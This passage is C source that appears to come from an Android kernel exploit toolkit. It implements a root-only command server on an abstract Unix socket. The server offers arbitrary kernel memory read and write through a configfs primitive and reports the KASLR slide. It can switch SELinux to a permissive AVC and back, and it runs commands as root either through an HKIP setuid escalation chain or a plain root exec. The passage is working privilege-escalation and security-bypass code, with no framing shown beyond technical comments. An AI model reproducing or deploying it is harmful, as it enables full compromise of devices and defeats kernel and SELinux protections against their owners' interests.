  if (checkroot_ref_clear(fd, out) != 0) {
    fprintf(out, "checkroot_ref clear failed after hkip escalation\n");
    fflush(out);
    return -1;
  }
  return 0;
}

/* hkip=1: HBN `priv su` path (permissive window -> HKIP setuid chain ->
 * full caps/3009 -> native AVC restore -> exec).
 * hkip=0: HBN `exec` path (plain root exec, no credential/policy churn).
 * All inherited kernel-primitive fds are closed before exec. */
static int rw_run_shell(int rw_fd, const char *cmd, FILE *out, int hkip) {
  int outfd = fileno(out);
  pid_t pid = fork();
  int st = 0;

  if (pid < 0) {
    return -1;
  }
  if (pid == 0) {
    if (hkip) {
      if (rw_install_permissive(rw_fd, out) != 0) {
        fflush(out);
        _exit(3);
      }
      if (rw_escalate_hkip(rw_fd, out) != 0) {
        (void)rw_restore_ptr(rw_fd, 1, out);
        fflush(out);
        _exit(4);
      }
      /* HBN: restore the native AVC immediately after escalation so the
       * system does not stay on the slow permissive-AVC path. */
      (void)rw_restore_ptr(rw_fd, 1, out);
      fflush(out);
    }
    int devnull = open("/dev/null", O_RDWR);
    if (devnull >= 0) {
      dup2(devnull, 0);
      if (devnull > 0) {
        close(devnull);
      }
    }
    if (outfd >= 0) {
      dup2(outfd, 1);
      dup2(outfd, 2);
      if (outfd > 2) {
        close(outfd);
      }
    }
    DIR *d = opendir("/proc/self/fd");
    if (d) {
      int dfd = dirfd(d);
      struct dirent *de;
      while ((de = readdir(d))) {
        if (de->d_name[0] == '.') {
          continue;
        }
        int fn = atoi(de->d_name);
        if (fn > 2 && fn != dfd) {
          close(fn);
        }
      }
      closedir(d);
    }
    if (!hkip) {
      int ef = open("/proc/self/attr/exec", O_WRONLY);
      if (ef >= 0) {
        ssize_t w = write(ef, "\n", 1);
        (void)w;
        close(ef);
      }
      gid_t grps[3] = {0, 1000, 2000};
      setgroups(3, grps);
      setresgid(0, 0, 0);
      setresuid(0, 0, 0);
    }
    signal(SIGPIPE, SIG_DFL);
    hu_set_root_env();
    execl("/system/bin/sh", "sh", "-c", cmd, (char *)NULL);
    execl("/system/bin/toybox", "sh", "-c", cmd, (char *)NULL);
    _exit(127);
  }
  while (waitpid(pid, &st, 0) < 0) {
    if (errno != EINTR) {
      return -1;
    }
  }
  return st;
}

/* task_struct lives in a dedicated SLUB cache without a usercopy whitelist;
 * reading it through the configfs copy_to_user primitive trips
 * CONFIG_HARDENED_USERCOPY (usercopy_abort at task_struct+TS_COMM_OFF) and
 * resets the device.  Use the procfs view instead: it is safe, needs no
 * kernel heap reads, and still lists pid/comm for the resident channel. */
static void rw_cmd_task(int fd, FILE *out) {
  DIR *d;
  struct dirent *de;
  int count = 0;

  (void)fd;
  d = opendir("/proc");
  if (!d) {
    fprintf(out, "task: /proc unavailable\n");
    return;
  }
  while ((de = readdir(d)) != NULL && count < 64) {
    char path[64];
    char comm[64];
    FILE *f;
    size_t n;

    if (de->d_name[0] < '1' || de->d_name[0] > '9') {
      continue;
    }
    snprintf(path, sizeof(path), "/proc/%s/comm", de->d_name);
    f = fopen(path, "r");
    if (!f) {
      continue;
    }
    if (!fgets(comm, sizeof(comm), f)) {
      fclose(f);
      continue;
    }
    fclose(f);
    n = strcspn(comm, "\r\n");
    comm[n] = '\0';
    fprintf(out, "  pid=%s comm=%s\n", de->d_name, comm);
    count++;
  }
  closedir(d);
  fprintf(out, "task: %d process(es) via procfs (no task_struct slab reads)\n",
          count);
}

static void rw_handle_line(int fd, FILE *out, char *line) {
  char cmd[32] = {0};
  char a1[64] = {0};
  char a2[1024] = {0};
  int nf;

  line[strcspn(line, "\r\n")] = '\0';
  nf = sscanf(line, "%31s %63s %1023s", cmd, a1, a2);
  if (nf <= 0 || !strcmp(cmd, "help")) {
    fprintf(out, "info | read <hexaddr> <len> | write <hexaddr> <hex> | task | "
                 "priv <su|perm|unperm|avcback|refresh|huoff> | exec <cmd> | "
                 "huoff | help\n");
  } else if (!strcmp(cmd, "info")) {
    fprintf(out, "pid=%d rw_fd=%d slide=0x%llx\n", getpid(), fd,
            (unsigned long long)kaslr_slide);
  } else if (!strcmp(cmd, "read")) {
    unsigned char buf[256];
    uint64_t kaddr;
    size_t len, i;

    if (nf < 3) {
      fprintf(out, "EINVAL\n");
      return;
    }
    kaddr = strtoull(a1, NULL, 16);
    len = (size_t)strtoul(a2, NULL, 0);
    if (!rw_addr_ok(kaddr) || !len || len > sizeof(buf)) {
      fprintf(out, "EINVAL\n");
    } else if (configfs_read_once(fd, (uintptr_t)kaddr, buf, len) !=
               (ssize_t)len) {
      fprintf(out, "EFAIL errno=%d\n", errno);
    } else {
      for (i = 0; i < len; i++) {
        fprintf(out, "%02x", buf[i]);
      }
      fprintf(out, "\n");
    }
  } else if (!strcmp(cmd, "write")) {
    unsigned char buf[256];
    uint64_t kaddr;
    size_t n;

    if (nf < 3) {
      fprintf(out, "EINVAL\n");
      return;
    }
    kaddr = strtoull(a1, NULL, 16);
    n = rw_parse_hex(a2, buf, sizeof(buf));
    if (!rw_addr_ok(kaddr) || !n) {
      fprintf(out, "EINVAL\n");
    } else if (rw_kwrite(fd, kaddr, buf, n) != 0) {
      fprintf(out, "EFAIL errno=%d\n", errno);
    } else {
      fprintf(out, "OK %zu\n", n);
    }
  } else if (!strcmp(cmd, "task")) {
    rw_cmd_task(fd, out);
  } else if (!strcmp(cmd, "priv")) {
    char *rest = line + 4;
    char op[32] = {0};
    char *cmdline;

    while (*rest == ' ') {
      rest++;
    }
    cmdline = rest;
    while (*cmdline && *cmdline != ' ') {
      cmdline++;
    }
    if (cmdline - rest >= (long)sizeof(op)) {
      fprintf(out, "ops: su <cmd> | perm | unperm | avcback | refresh\n");
      return;
    }
    memcpy(op, rest, (size_t)(cmdline - rest));
    while (*cmdline == ' ') {
      cmdline++;
    }
    if (!op[0]) {
      fprintf(out, "ops: su <cmd> | perm | unperm | avcback | refresh\n");
    } else if (!strcmp(op, "refresh")) {
      (void)rw_refresh(fd, out);
    } else if (!strcmp(op, "avcback")) {
      (void)rw_restore_ptr(fd, 1, out);
    } else if (!strcmp(op, "unperm")) {
      (void)rw_restore_ptr(fd, 0, out);
    } else if (!strcmp(op, "perm")) {
      (void)rw_install_permissive(fd, out);
    } else if (!strcmp(op, "huoff")) {
      fprintf(out, "OK huoff\n");
      fflush(out);
      if (getppid() > 1) {
        kill(getppid(), SIGUSR1);
      }
    } else if (!strcmp(op, "su")) {
      if (!*cmdline) {
        fprintf(out, "su: missing command\n");
      } else {
        int st;
        fprintf(out, "su cmd=[%s]\n", cmdline);
        fflush(out);
        st = rw_run_shell(fd, cmdline, out, 1);
        fprintf(out, "child status=%d\n", st);
      }
    } else {
      fprintf(out, "ops: su <cmd> | perm | unperm | avcback | refresh\n");
    }
  } else if (!strcmp(cmd, "exec")) {
    char *rest = line + 4;
    while (*rest == ' ') {
      rest++;
    }
    if (*rest) {
      int st;
      fflush(out);
      st = rw_run_shell(fd, rest, out, 0);
      fprintf(out, "exit=%d\n", st);
    } else {
      fprintf(out, "exec: missing command\n");
    }
  } else if (!strcmp(cmd, "huoff")) {
    fprintf(out, "OK huoff\n");
    fflush(out);
    if (getppid() > 1) {
      kill(getppid(), SIGUSR1);
    }
  } else {
    fprintf(out, "unknown: %s\n", cmd);
  }
}

static void rw_handle_conn(int cfd, int rw_fd) {
  FILE *f = fdopen(cfd, "r+");
  char line[RW_LINE_MAX];

  if (!f) {
    close(cfd);
    return;
  }
  while (fgets(line, sizeof(line), f)) {
    rw_handle_line(rw_fd, f, line);
    fflush(f);
  }
  fclose(f);
}

int rw_sock_init(void) {
  int s = socket(AF_UNIX, SOCK_STREAM | SOCK_CLOEXEC, 0);
  if (s < 0) {
    return -1;
  }
  int one = 1;
  setsockopt(s, SOL_SOCKET, SO_REUSEADDR, &one, sizeof(one));
  int flags = fcntl(s, F_GETFL, 0);
  if (flags >= 0) {
    fcntl(s, F_SETFL, flags | O_NONBLOCK);
  }
  struct sockaddr_un sun;
  memset(&sun, 0, sizeof(sun));
  sun.sun_family = AF_UNIX;
  sun.sun_path[0] = 0;
  const char *name = RW_ABSTRACT_SOCK;
  size_t namelen = strlen(name);
  memcpy(sun.sun_path + 1, name, namelen);
  socklen_t len = (socklen_t)(sizeof(sa_family_t) + 1 + namelen);
  if (bind(s, (struct sockaddr *)&sun, len) < 0) {
    close(s);
    return -1;
  }
  if (listen(s, 4) < 0) {
    close(s);
    return -1;
  }
  return s;
}

void rw_sock_pump(int srv_fd, int rw_fd) {
  if (srv_fd < 0) {
    return;
  }
  for (;;) {
    int cfd = accept(srv_fd, NULL, NULL);
    if (cfd < 0) {
      break;
    }
    {
      struct ucred cr;
      socklen_t clen = sizeof(cr);
      unsigned peer_uid = 0xffffffffu;
      if (getsockopt(cfd, SOL_SOCKET, SO_PEERCRED, &cr, &clen) == 0) {
        peer_uid = (unsigned)cr.uid;
      }
      if (peer_uid != 0) {
        dprintf(cfd, "rw: peer denied uid=%u\n", peer_uid);
        close(cfd);
        continue;
      }
    }
    pid_t pid = fork();
    if (pid == 0) {
      close(srv_fd);
      rw_handle_conn(cfd, rw_fd);
      _exit(0);
    }
    close(cfd);
  }
}